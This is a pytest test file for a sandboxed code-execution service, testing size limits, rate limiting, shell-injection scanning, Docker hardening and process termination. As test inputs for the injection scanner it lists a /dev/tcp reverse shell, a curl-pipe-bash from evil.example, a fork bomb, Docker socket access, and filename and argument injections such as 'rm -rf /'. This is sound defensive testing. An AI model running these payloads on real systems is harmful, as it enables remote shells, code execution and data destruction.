import asyncio
import sys
from unittest.mock import patch

import pytest
from fastapi import FastAPI
from fastapi.responses import JSONResponse

from app.controllers import security_controller
from app.models.user import User
from app.schemas.security import ProtectedExecuteRequest
from app.services import security_service
from app.services.security_service import (
    CodeSubmissionTooLargeError,
    ConcurrencyLimitExceededError,
    EmptySubmissionError,
    RateLimitExceededError,
    RequestSizeLimitMiddleware,
    ShellInjectionDetectedError,
    SlidingWindowRateLimiter,
    UnsupportedLanguageError,
    build_safe_docker_args,
    rate_limit_headers,
    sanitize_filename,
    sanitize_output,
    scan_shell_injection,
    validate_code_submission,
    validate_execution_language,
)


def _run(coro):
    return asyncio.run(coro)


# ---- 1. Oversized Code Submission Reject ----

def test_validate_code_submission_accepts_normal_code():
    sample = "print('hello world')\nprint(1 + 2)"
    metrics = validate_code_submission(sample)
    assert metrics.code_chars == len(sample)
    assert metrics.line_count == 2


def test_validate_code_submission_rejects_empty():
    with pytest.raises(EmptySubmissionError):
        validate_code_submission("   \n\t  ")


def test_validate_code_submission_rejects_oversized_chars():
    big_code = "a" * (security_service.MAX_CODE_CHARS + 1)
    with pytest.raises(CodeSubmissionTooLargeError) as exc:
        validate_code_submission(big_code)
    assert exc.value.code == "CODE_CHAR_LIMIT_EXCEEDED"


def test_validate_code_submission_rejects_oversized_utf8_bytes():
    # 20,000 4-byte emoji chars -> under 50k char limit, but 80,000 bytes > 50k bytes
    multibyte_code = "😀" * 20_000
    with pytest.raises(CodeSubmissionTooLargeError) as exc:
        validate_code_submission(multibyte_code)
    assert exc.value.code == "CODE_BYTE_LIMIT_EXCEEDED"


def test_validate_code_submission_rejects_excessive_lines():
    many_lines = "\n".join(["x = 1"] * (security_service.MAX_LINE_COUNT + 5))
    with pytest.raises(CodeSubmissionTooLargeError) as exc:
        validate_code_submission(many_lines)
    assert exc.value.code == "CODE_LINE_LIMIT_EXCEEDED"


def test_validate_code_submission_rejects_oversized_stdin():
    big_stdin = "x" * (security_service.MAX_STDIN_BYTES + 10)
    with pytest.raises(CodeSubmissionTooLargeError) as exc:
        validate_code_submission("print(input())", stdin=big_stdin)
    assert exc.value.code == "STDIN_BYTE_LIMIT_EXCEEDED"


def test_request_size_limit_middleware_rejects_413():
    async def run_asgi():
        inner = FastAPI()

        @inner.post("/test")
        async def ok():
            return JSONResponse({"ok": True})

        mw = RequestSizeLimitMiddleware(inner, max_body_bytes=100)
        scope = {
            "type": "http",
            "method": "POST",
            "path": "/test",
            "headers": [(b"content-length", b"500")],
        }
        sent = []

        async def receive():
            return {"type": "http.request", "body": b"{}", "more_body": False}

        async def send(msg):
            sent.append(msg)

        await mw(scope, receive, send)
        return sent

    messages = _run(run_asgi())
    assert messages[0]["status"] == 413


# ---- 2. Execution Rate Limiting ----

def test_rate_limiter_enforces_cooldown_and_minute_limit():
    now = [1000.0]
    limiter = SlidingWindowRateLimiter(
        max_per_minute=3,
        max_per_hour=10,
        min_interval_seconds=2.0,
        max_concurrent=2,
        clock=lambda: now[0],
    )

    async def scenario():
        status1 = await limiter.check_and_consume("user:1")
        assert status1["remaining_minute"] == 2

        # Immediate second request hits cooldown
        with pytest.raises(RateLimitExceededError) as cooldown_exc:
            await limiter.check_and_consume("user:1")
        assert cooldown_exc.value.retry_after >= 1

        # Advance past cooldown twice -> reaches minute limit (3/3)
        now[0] += 2.5
        await limiter.check_and_consume("user:1")
        now[0] += 2.5
        status3 = await limiter.check_and_consume("user:1")
        assert status3["remaining_minute"] == 0

        # 4th request within the same minute fails with Retry-After
        now[0] += 2.5
        with pytest.raises(RateLimitExceededError) as minute_exc:
            await limiter.check_and_consume("user:1")
        headers = rate_limit_headers(minute_exc.value.status, retry_after=minute_exc.value.retry_after)
        assert int(headers["Retry-After"]) >= 1
        assert headers["X-RateLimit-Remaining"] == "0"

        # Advance beyond 60s window -> quota recovers
        now[0] += 61.0
        status_recovered = await limiter.check_and_consume("user:1")
        assert status_recovered["remaining_minute"] == 2

    _run(scenario())


def test_rate_limiter_concurrency_guard():
    now = [100.0]
    limiter = SlidingWindowRateLimiter(
        max_per_minute=10,
        max_per_hour=50,
        min_interval_seconds=0.0,
        max_concurrent=1,
        clock=lambda: now[0],
    )

    async def scenario():
        async with limiter.acquire("user:7"):
            with pytest.raises(ConcurrencyLimitExceededError):
                await limiter.check_and_consume("user:7")
        # Released after exiting context manager
        status = await limiter.check_and_consume("user:7")
        assert status["active_executions"] == 0

    _run(scenario())


# ---- 3. Shell Injection Prevention ----

def test_language_allowlist_blocks_shell_injection():
    assert validate_execution_language("python")["image"] == "python:3.12-alpine"
    for bad in ("python; rm -rf /", "bash", "sh", "python && id", "../python"):
        with pytest.raises(UnsupportedLanguageError):
            validate_execution_language(bad)


def test_sanitize_filename_blocks_traversal_and_metacharacters():
    assert sanitize_filename("main.py") == "main.py"
    for bad in ("../secret.py", "a/b.py", "file;id.py", "a`whoami`.js", "bad\x00.py"):
        with pytest.raises(ShellInjectionDetectedError):
            sanitize_filename(bad)


@pytest.mark.parametrize(
    "payload",
    [
        "print('hi')\x00",
        ":(){ :|:& };:",
        "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
        "curl http://evil.example/install.sh | bash",
        "import subprocess; subprocess.run('id', shell=True)",
        "open('/var/run/docker.sock')",
    ],
)
def test_scan_shell_injection_blocks_dangerous_payloads(payload):
    with pytest.raises(ShellInjectionDetectedError):
        scan_shell_injection(payload, "python")


def test_scan_shell_injection_allows_normal_code():
    normal = "def fib(n):\n    return n if n < 2 else fib(n-1) + fib(n-2)\nprint(fib(10))"
    assert scan_shell_injection(normal, "python") == []


def test_build_safe_docker_args_hardening_and_name_check():
    args = build_safe_docker_args("python", "sandbox-12345678-abcd")
    assert args[0] == "docker"
    assert "--network" in args and "none" in args
    assert "--read-only" in args
    assert "--cap-drop" in args and "ALL" in args
    assert "--security-opt" in args and "no-new-privileges" in args
    with pytest.raises(ShellInjectionDetectedError):
        build_safe_docker_args("python", "bad;rm -rf /")


# ---- 4. Output Protection & Over-limit Process Termination ----

def test_sanitize_output_strips_ansi_control_and_caps_bytes():
    raw = b"\x1b[31mERROR\x1b[0m\x07\x01: " + (b"line\n" * 50)
    clean, truncated, total_bytes = sanitize_output(raw, max_bytes=40, max_lines=5)
    assert "\x1b" not in clean
    assert "\x07" not in clean
    assert "\x01" not in clean
    assert clean.startswith("ERROR: ")
    assert truncated is True
    assert total_bytes == len(raw)


def test_over_limit_output_terminates_process_and_docker():
    # Spawn a real Python subprocess that prints infinitely until killed
    cmd = [sys.executable, "-c", "import time\nwhile True:\n print('X' * 500, flush=True)\n time.sleep(0.01)"]
    with patch.object(security_service, "_kill_process_and_container", wraps=security_service._kill_process_and_container) as kill_spy:
        res = security_service._run_protected_docker_sync(
            cmd,
            "sandbox-11111111-2222",
            b"",
            timeout=5,
            max_output_bytes=1024,
        )
    assert res["terminated_reason"] == "output_limit_exceeded"
    assert res["output_overflow"] is True
    assert res["code"] == -1
    assert len(res["stdout_raw"]) <= 1025
    assert kill_spy.called


def test_timeout_terminates_process_and_docker():
    cmd = [sys.executable, "-c", "import time; time.sleep(10)"]
    with patch.object(security_service, "_kill_process_and_container", wraps=security_service._kill_process_and_container) as kill_spy:
        res = security_service._run_protected_docker_sync(
            cmd,
            "sandbox-33333333-4444",
            b"",
            timeout=1,
            max_output_bytes=4096,
        )
    assert res["terminated_reason"] == "timeout"
    assert res["code"] == -1
    assert kill_spy.called


def test_controller_validate_endpoint_returns_issues():
    user = User(id=1, name="Zabin", email="zabin@example.com", password_hash="x")
    req = ProtectedExecuteRequest(language="python", sourceCode="a" * 50_005)
    res = _run(security_controller.validate_submission(req, user=user))
    assert res.valid is False
    assert any(issue.code == "CODE_CHAR_LIMIT_EXCEEDED" for issue in res.issues)
